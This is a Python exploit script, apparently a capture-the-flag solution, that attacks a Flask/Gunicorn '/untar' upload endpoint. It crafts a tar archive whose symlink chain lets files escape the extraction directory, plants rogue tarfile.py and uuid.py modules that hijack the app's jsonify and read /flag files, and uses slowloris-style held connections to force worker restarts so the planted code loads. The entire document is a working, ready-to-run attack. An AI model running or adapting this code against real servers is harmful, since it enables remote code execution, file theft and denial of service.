#!/usr/bin/env python3
import argparse
import io
import lzma
import re
import socket
import tarfile
import time
from urllib.parse import urlparse

import requests


def add_symlink(tar, name: str, target: str) -> None:
    ti = tarfile.TarInfo(name)
    ti.type = tarfile.SYMTYPE
    ti.linkname = target
    ti.mtime = ti.uid = ti.gid = 0
    ti.uname = ti.gname = ""
    tar.addfile(ti)


def add_file(tar, name: str, data: bytes) -> None:
    ti = tarfile.TarInfo(name)
    ti.type = tarfile.REGTYPE
    ti.size = len(data)
    ti.mtime = ti.uid = ti.gid = 0
    ti.uname = ti.gname = ""
    tar.addfile(ti, io.BytesIO(data))


def create_payload() -> bytes:
    buf = io.BytesIO()

    # Keep the original successful gh-149486 chain.
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.GNU_FORMAT) as tar:
        links = [
            ("", "."),
            ("a/", ".."),
            ("", "dummy"),
            ("", "a"),
            ("b/", ".."),
            ("", "dummy"),
            ("", "a/b"),
        ]

        for name, target in links:
            add_symlink(tar, name, target)

        # app.py does:
        #   from flask import Flask, request, jsonify
        #   import os, shutil, uuid, tarfile
        #
        # At import time, app is already in sys.modules and jsonify exists as a module
        # global, so we replace app.jsonify. Later untar_file() calls that global name.
        #
        # IMPORTANT: this module also defines tarfile.open(), so flag reading must use
        # builtins.open(), not bare open().
        payload_tarfile = b"""import sys,glob,builtins
def _flag():
 p=glob.glob('/flag*')
 return builtins.open(p[0]).read() if p else 'NO_FLAG_FILE'
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 def q(*a,**k):
  return j({'flag':_flag()})
 m.jsonify=q
class T:
 def __enter__(s): return s
 def __exit__(s,*a): pass
 def extractall(s,*a,**k): pass
def open(*a,**k): return T()
"""
        add_file(tar, "tarfile.py", payload_tarfile)

        payload_uuid = b"""import sys,glob,builtins
class U:
 @property
 def hex(s): return '1'
def uuid4(): return U()
def _flag():
 p=glob.glob('/flag*')
 return builtins.open(p[0]).read() if p else 'NO_FLAG_FILE'
m=sys.modules.get('app')
if m and hasattr(m,'jsonify'):
 j=m.jsonify
 def q(*a,**k):
  return j({'flag':_flag()})
 m.jsonify=q
"""
        add_file(tar, "uuid.py", payload_uuid)

    data = lzma.compress(buf.getvalue(), preset=9 | lzma.PRESET_EXTREME)
    print(f"[+] payload tar.xz size = {len(data)} bytes")
    return data


def post_tar(base_url: str, data: bytes, filename: str = "payload.tar") -> requests.Response:
    url = base_url.rstrip("/") + "/untar"
    files = {"file": (filename, data, "application/x-tar")}
    r = requests.post(url, files=files, timeout=12)
    print(f"[+] POST /untar => {r.status_code} {r.text.strip()}")
    return r


def make_dummy_tar() -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        add_file(tar, "dummy.txt", b"dummy")
    return buf.getvalue()


def open_blocking_socket(host: str, port: int) -> socket.socket:
    boundary = "x"
    # Content-Length must be <= 1024, otherwise Flask returns 413 immediately.
    # Send less than this, then keep the socket open so the Gunicorn sync worker blocks.
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        "Content-Type: application/x-tar\r\n"
        "\r\n"
    ).encode()

    content_length = 1000
    assert len(body) < content_length

    s = socket.create_connection((host, port), timeout=5)
    req = (
        "POST /untar HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: slowloris\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {content_length}\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
    ).encode()

    s.sendall(req)
    s.sendall(body)
    return s


def restart_workers(base_url: str, workers: int, wait: int) -> None:
    u = urlparse(base_url)
    host = u.hostname or "127.0.0.1"
    port = u.port or (443 if u.scheme == "https" else 80)

    print(f"[+] blocking {workers} workers with incomplete <=1KB requests")
    socks = []
    for i in range(workers):
        try:
            socks.append(open_blocking_socket(host, port))
            print(f"    opened socket {i+1}/{workers}")
        except Exception as e:
            print(f"    failed socket {i+1}/{workers}: {e!r}")

    print(f"[+] waiting {wait}s for Gunicorn timeout/reboot")
    for i in range(wait, 0, -1):
        print(f"\r    {i:02d}s remaining", end="")
        time.sleep(1)
    print()

    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url", help="Example: http://127.0.0.1:5555 or http://chall.blackpinker.com:20586")
    ap.add_argument("--skip-upload", action="store_true")
    ap.add_argument("--workers", type=int, default=8, help="Use >=4 to kill all Gunicorn workers reliably")
    ap.add_argument("--wait", type=int, default=45)
    ap.add_argument("--tries", type=int, default=20)
    args = ap.parse_args()

    if not args.skip_upload:
        payload = create_payload()
        r = post_tar(args.base_url, payload, "payload.tar")
        if r.status_code != 200:
            print("[-] upload failed, stop here")
            return

    restart_workers(args.base_url, args.workers, args.wait)

    dummy = make_dummy_tar()
    print("[+] triggering patched jsonify")
    for i in range(1, args.tries + 1):
        try:
            r = post_tar(args.base_url, dummy, "dummy.tar")
            txt = r.text.strip()
            print(f"    try {i}/{args.tries}: {txt}")
            if "flag" in txt or re.search(r"[A-Z0-9_-]+\\{", txt):
                print("[+] possible flag response above")
                return
        except Exception as e:
            print(f"    try {i}/{args.tries}: {e!r}")
        time.sleep(1)

    print("[-] no flag response yet. If upload was 200, run again with --skip-upload --workers 12 --wait 60")


if __name__ == "__main__":
    main()
